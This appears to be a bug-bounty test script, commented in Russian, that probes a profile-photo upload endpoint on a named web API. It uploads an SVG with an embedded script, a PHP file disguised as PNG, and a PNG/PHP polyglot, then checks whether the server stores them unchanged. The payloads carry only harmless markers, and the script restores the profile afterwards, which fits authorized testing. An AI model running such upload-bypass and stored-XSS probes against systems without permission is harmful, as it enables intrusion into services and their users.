#!/usr/bin/env bash
# upload_mime_probe.sh — Шаг 7.2: валидация типа/содержимого в POST /v1/user/update
#
# Задача: выяснить, проверяет ли сервер РЕАЛЬНОЕ содержимое файла (magic bytes)
# или доверяет присланному Content-Type + расширению, и сохраняет ли байты
# как есть (без ре-энкодинга) в data-URI профиля.
#
# Механика из 7.1: photo_upload -> data:<mime>;base64,<bytes> прямо в БД, без
# записи на диск. Значит важно: (а) какой MIME попадёт в data-URI,
# (б) сохранятся ли байты байт-в-байт, (в) отклонит ли сервер не-картинку.
#
# Payload'ы (по одному на запрос, с паузой):
#   A: SVG с <script>            type=image/svg+xml  probe.svg
#   B: PHP-код без картинки      type=image/png      probe.php
#   C: PNG-magic + PHP           type=image/png      probe.png
#
# Только свой профиль ACC1. Размеры <1 КБ. В конце — попытка откатить image.
# Usage: bash _tools/upload_mime_probe.sh
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh

H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
JWT="${MR_ACC1_JWT:-}"
if [ -z "$JWT" ]; then echo "no MR_ACC1_JWT in .env" >&2; exit 1; fi

OUT="_session/_tmp/upload_mime_probe.txt"
W=/tmp/mr72
rm -rf "$W"; mkdir -p "$W"
: > "$OUT"
log() { echo "$@" | tee -a "$OUT"; }

# ---------- payload'ы ----------
# A: валидный SVG со скриптом (маркер MR72_SVG)
cat > "$W/a.svg" <<'SVG'
<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"><script>alert('MR72_SVG_MARKER')</script><rect width="20" height="20" fill="#c33"/></svg>
SVG
# B: PHP без магии картинки (маркер MR72_PHP)
printf '<?php echo "MR72_PHP_MARKER"; ?>' > "$W/b.php"
# C: PNG magic bytes + PHP (полиглот по префиксу)
printf '\x89PNG\r\n\x1a\n<?php echo "MR72_PHP_MARKER"; ?>' > "$W/c.png"
# D: эталонный 1x1 PNG для отката
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==' | base64 -d > "$W/ok.png" 2>/dev/null

for f in a.svg b.php c.png ok.png; do
  log "payload $f: $(wc -c < "$W/$f") bytes  sha256=$(sha256sum "$W/$f" | cut -c1-16)"
done
file -b "$W/a.svg" "$W/b.php" "$W/c.png" 2>/dev/null | sed 's/^/  file: /' | tee -a "$OUT"

# ---------- helpers ----------
prof() { # prof <tag> -> http code; тело в $W/p_<tag>.json
  local tag=$1
  curl -s -m 40 -g -H "Authorization: Bearer $JWT" -H "$H_BB" \
    "$API/user/profile" -o "$W/p_$tag.json" -w '%{http_code}'
}

msg() { # msg <file> -> "message" из JSON ответа
  python3 - "$1" <<'PY'
import json,sys
try: d=json.load(open(sys.argv[1]))
except Exception: print("(не JSON)"); raise SystemExit
print(str(d.get('message') or d.get('status')))
PY
}

analyze() { # analyze <label> <http> <uploaded_file>
  python3 - "$W" "$1" "$2" "$3" <<'PY' | tee -a "$OUT"
import base64, hashlib, json, sys, os
W, label, http, up = sys.argv[1:5]
pf = os.path.join(W, 'cur.json')
try:
    d = json.load(open(pf))
    img = (d.get('data') or {}).get('image') or ''
except Exception as e:
    print(f"RESULT {label} http={http} ERROR=profile_not_json({e})"); raise SystemExit
orig = open(up, 'rb').read()
mime = b64 = ''
if img.startswith('data:'):
    head, _, b64 = img.partition(',')
    mime = head[5:].split(';')[0]
    try:
        dec = base64.b64decode(b64 + '===')
    except Exception:
        dec = b''
else:
    dec = img.encode()
marker = b'MR72_' in dec
sv = b'<script' in dec.lower()
print(f"RESULT {label} http={http} mime={mime or '-'} stored_bytes={len(dec)} "
      f"sent_bytes={len(orig)} sha_match={'yes' if hashlib.sha256(dec).digest()==hashlib.sha256(orig).digest() else 'no'} "
      f"marker_in_stored={'yes' if marker else 'no'} script_tag={'yes' if sv else 'no'} "
      f"datauri={'yes' if img.startswith('data:') else 'no'}")
if img.startswith('data:'):
    print(f"  prefix: {img[:72]}")
else:
    print(f"  image: {img[:72]!r}")
PY
}

# ---------- 1. baseline ----------
log ""
log "### $(date -Is)  1. profile BEFORE (ACC1)"
code=$(prof before); cp "$W/p_before.json" "$W/cur.json"
NAME=$(python3 -c "import json;print((json.load(open('$W/p_before.json')).get('data') or {}).get('name') or '')")
IMG0=$(python3 -c "import json;d=(json.load(open('$W/p_before.json')).get('data') or {}).get('image') or '';print(d[:60])")
log "http=$code name=$NAME image_before=${IMG0:-<empty>}"
sleep 2

up() { # up <label> <file> <filename> <ctype>
  local label=$1 file=$2 fname=$3 ctype=$4
  log ""
  log "### payload $label: $fname  declared-type=$ctype"
  local code
  code=$(curl -s -m 60 -g -X POST -H "Authorization: Bearer $JWT" -H "$H_BB" \
    -F "ProfileForm[name]=$NAME" \
    -F "ProfileForm[photo_upload]=@$file;filename=$fname;type=$ctype" \
    "$API/user/update" -o "$W/u_$label.json" -w '%{http_code}')
  log "update_http=$code message=$(msg "$W/u_$label.json")"
  sleep 3
  local pc
  pc=$(prof "after_$label"); cp "$W/p_after_$label.json" "$W/cur.json"
  log "profile_http=$pc"
  analyze "$label" "$code" "$file"
  sleep 2
}

# ---------- 2. payload'ы (по одному) ----------
up A "$W/a.svg" probe.svg "image/svg+xml"
up B "$W/b.php" probe.php "image/png"
up C "$W/c.png" probe.png "image/png"

# ---------- 3. откат ----------
log ""
log "### restore: сначала пробуем очистить image напрямую"
code=$(curl -s -m 60 -g -X POST -H "Authorization: Bearer $JWT" -H "$H_BB" \
  -F "ProfileForm[name]=$NAME" -F "ProfileForm[image]=" \
  "$API/user/update" -o "$W/u_clear.json" -w '%{http_code}')
log "clear_http=$code message=$(msg "$W/u_clear.json")"
sleep 3
pc=$(prof "after_clear"); cp "$W/p_after_clear.json" "$W/cur.json"
CUR=$(python3 -c "import json;d=(json.load(open('$W/p_after_clear.json')).get('data') or {}).get('image') or '';print(d[:40])")
log "profile_http=$pc image_now=${CUR:-<empty>}"

if [ -n "$CUR" ]; then
  log "clear не сработал -> возвращаем валидный 1x1 PNG"
  up D "$W/ok.png" probe.png "image/png"
fi

log ""
log "=== END  $(date -Is) ==="
